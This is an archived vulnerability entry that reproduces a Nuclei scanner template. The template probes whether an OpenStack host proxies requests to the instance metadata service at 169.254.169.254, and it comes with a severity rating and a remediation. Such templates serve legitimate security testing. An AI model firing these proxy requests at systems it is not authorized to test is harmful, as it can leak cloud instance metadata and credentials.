---
title: 'metadata-service-openstack: Openstack Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Metadata Service OpenStack
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-openstack.yaml
biupoc_url: https://poc.biu.life/ti/cTaDy42tEtnTFP4pi5ZYMJR2isM_DyVoNgWheqWJQl8FS9cmFzhAAimKIOZs2--mvSXGk_qBVW53eJ-DP45vYIqMMBw
references:
- https://docs.openstack.org/nova/latest/admin/metadata-service.html
- https://docs.openstack.org/nova/rocky/user/metadata-service.html
- https://docs.openstack.org/nova/latest/user/metadata.html
- https://stackoverflow.com/questions/63378976/why-i-cannot-access-openstack-metadata-service
- https://leftasexercise.com/2020/03/30/openstack-neutron-handling-instance-metadata/
- https://docs.redhat.com/en/documentation/red_hat_openstack_platform/13/html/instances_and_images_guide/adding-metadata-to-instances
- https://www.sebastien-han.fr/blog/2012/07/11/play-with-openstack-instance-metadata/
- https://madorn.com/openstack-metadata-service.html
- https://computingforgeeks.com/fix-cloud-init-cannot-access-metadata-on-openstack/
- https://github.com/kubernetes/cloud-provider-openstack/issues/372
---

# metadata-service-openstack: Openstack Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cTaDy42tEtnTFP4pi5ZYMJR2isM_DyVoNgWheqWJQl8FS9cmFzhAAimKIOZs2--mvSXGk_qBVW53eJ-DP45vYIqMMBw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metadata Service OpenStack
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Openstack host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-openstack

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Openstack Metadata Service Check
  author: sullo
  severity: critical
  description: The Openstack host is configured as a proxy which allows access to the instance metadata service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://docs.openstack.org/nova/latest/admin/metadata-service.html
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,openstack,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/openstack/latest HTTP/1.1
        Host: {{hostval}}

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "vendor_data.json"
# digest: 4b0a00483046022100a226bf7cf04e0980bfd7934476246fe72f473f89279ba37fe616016f28314aec0221008dff02ddb8aafedba267480948e8ebc26b395f8030c52563eec3c910ad443ff9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-openstack-openstack-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-openstack-openstack-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-openstack.yaml
- https://docs.openstack.org/nova/latest/admin/metadata-service.html
- https://docs.openstack.org/nova/rocky/user/metadata-service.html
- https://docs.openstack.org/nova/latest/user/metadata.html
- https://stackoverflow.com/questions/63378976/why-i-cannot-access-openstack-metadata-service
- https://leftasexercise.com/2020/03/30/openstack-neutron-handling-instance-metadata/
- https://docs.redhat.com/en/documentation/red_hat_openstack_platform/13/html/instances_and_images_guide/adding-metadata-to-instances
- https://www.sebastien-han.fr/blog/2012/07/11/play-with-openstack-instance-metadata/
- https://madorn.com/openstack-metadata-service.html
- https://computingforgeeks.com/fix-cloud-init-cannot-access-metadata-on-openstack/
- https://github.com/kubernetes/cloud-provider-openstack/issues/372
